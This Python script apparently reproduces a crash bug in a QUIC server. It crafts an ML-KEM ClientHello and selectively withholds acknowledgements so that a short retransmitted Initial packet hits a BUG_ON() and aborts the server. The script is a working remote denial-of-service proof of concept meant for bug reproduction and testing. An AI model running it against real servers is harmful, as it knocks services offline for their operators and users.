#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-or-later

"""Reproduce the short Initial packet BUG_ON() of qc_txb_store().

The ClientHello offers an MLKEM1024 key share, built from random but
canonical FIPS 203 coefficients. No ML-KEM secret is needed: the handshake
is never completed, only Initial keys (derived from the connection ID) are
used. The server then sends a ServerHello of about 1.7 kB, spanning two
Initial packets.

The client withholds the first fragment and waits longer than the loss time
threshold (nine eighths of the 333 ms initial RTT), then acknowledges the
second fragment only. The server declares the first fragment lost and
reduces its congestion window, while the retransmission needs more room than
what remains and Handshake data are still pending. The fragment is built as
a short unpadded Initial packet and the process aborts on the BUG_ON() of
qc_txb_store().
"""

import argparse
import os
import random
import struct
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "qclient"))

from qclient import QClient, ext, tls_hs, tp_encode  # noqa: E402
from qcrypto import varint                          # noqa: E402

MLKEM1024 = 0x0202
MLKEM1024_PUBKEY_LEN = 1568
MLKEM1024_Q = 3329


def mlkem1024_keyshare():
    """Build a canonical FIPS 203 ML-KEM-1024 encapsulation key.

    This is only a key share: the four polynomials are random and the shared
    secret is never computed. OpenSSL checks that the encoded coefficients
    are lower than q, hence the canonical values.
    """
    out = bytearray()
    for _ in range(512):
        c0 = random.randrange(MLKEM1024_Q)
        c1 = random.randrange(MLKEM1024_Q)
        out.append(c0 & 0xff)
        out.append(((c0 >> 8) & 0x0f) | ((c1 & 0x0f) << 4))
        out.append((c1 >> 4) & 0xff)
    out += os.urandom(32)  # matrix recovery seed
    assert len(out) == MLKEM1024_PUBKEY_LEN
    return bytes(out)


def client_hello(scid, sni=b"localhost", alpn=b"h3"):
    ek = mlkem1024_keyshare()
    tp = tp_encode([(0x0f, scid), (0x04, varint(1 << 20)),
                    (0x05, varint(1 << 18)), (0x06, varint(1 << 18)),
                    (0x07, varint(1 << 18)), (0x08, varint(100)),
                    (0x09, varint(100)), (0x01, varint(30000)),
                    (0x03, varint(1500))])
    exts = (ext(0, struct.pack(">HBH", len(sni) + 3, 0, len(sni)) + sni) +
            ext(10, struct.pack(">HH", 2, MLKEM1024)) +
            ext(13, b"\x00\x08\x04\x03\x08\x04\x04\x01\x05\x03") +
            ext(16, struct.pack(">HB", len(alpn) + 1, len(alpn)) + alpn) +
            ext(43, b"\x02\x03\x04") +
            ext(51, struct.pack(">HHH", 4 + len(ek), MLKEM1024, len(ek)) + ek) +
            ext(0x39, tp))
    body = (b"\x03\x03" + os.urandom(32) + b"\x00" +
            b"\x00\x02\x13\x01" + b"\x01\x00" +
            struct.pack(">H", len(exts)) + exts)
    return tls_hs(1, body)


def server_alive(addr):
    """Check that the process still answers a new connection."""
    try:
        c = CraftedClient(addr)
        ch = client_hello(c.scid)
        mid = len(ch) // 2
        for off, data in ((0, ch[:mid]), (mid, ch[mid:])):
            frm = b"\x06" + varint(off) + varint(len(data)) + data
            c.send_long(0, frm, pad_to=1252)
        c.recv_all(0.5, until=lambda: c.sh_first_pn is not None)
        return c.sh_first_pn is not None
    except OSError:
        return False


class CraftedClient(QClient):
    """QUIC client which never completes the TLS handshake."""

    def __init__(self, addr):
        super().__init__(addr, timeout=2.0)
        self.sh_first_pn = None

    # The ServerHello carries an MLKEM1024 key share: do not try to derive
    # TLS keys from it.
    def _try_sh(self):
        return False

    def on_frames(self, space, frames):
        # Record the Initial packet which carries the first ServerHello byte.
        for t, info in frames:
            if t == 0x06 and space == 0 and info[0] == 0:
                self.sh_first_pn = self.largest[0]
        super().on_frames(space, frames)


def main():
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--addr", required=True)
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("--loss-wait", type=float, default=0.45,
                    help="delay before triggering loss detection "
                         "(default: 0.45s)")
    args = ap.parse_args()

    c = CraftedClient((args.addr, args.port))
    print("READY", flush=True)

    # Split the ClientHello over two padded 1252-byte Initial datagrams.
    # 2 * 1252 received bytes grant the server exactly 7512 bytes of
    # amplification budget.
    ch = client_hello(c.scid)
    mid = len(ch) // 2
    for off, data in ((0, ch[:mid]), (mid, ch[mid:])):
        frm = b"\x06" + varint(off) + varint(len(data)) + data
        c.send_long(0, frm, pad_to=1252)

    # Let the server send the ServerHello flight.
    c.recv_all(0.3)
    if c.sh_first_pn is None:
        print("no ServerHello received", flush=True)
        return 1
    last = max(c.rx_pns[0])
    if last <= c.sh_first_pn:
        print("ServerHello does not span several Initial packets (pn=%d)" %
              c.sh_first_pn, flush=True)
        return 1
    print("ServerHello first pn=%d last pn=%d crypto=%d bytes" %
          (c.sh_first_pn, last, len(c.crypto_stream(0))), flush=True)

    # Wait more than 9/8 of the initial RTT (333 ms by default).
    time.sleep(args.loss_wait)

    # Acknowledge every Initial packet after the first ServerHello fragment,
    # never the fragment itself: it must be declared lost.
    pns = [p for p in c.rx_pns[0] if p > c.sh_first_pn]
    c.send_long(0, QClient.ack_for(pns), pad_to=1252)
    print("acked %r" % (sorted(pns),), flush=True)

    # Let the server process the acknowledgement. On the vulnerable build
    # it aborts, so a new connection can no longer be answered.
    time.sleep(0.3)
    if not server_alive((args.addr, args.port)):
        print("server no longer responds", flush=True)
        return 1
    print("DONE", flush=True)
    return 0


if __name__ == "__main__":
    sys.exit(main())
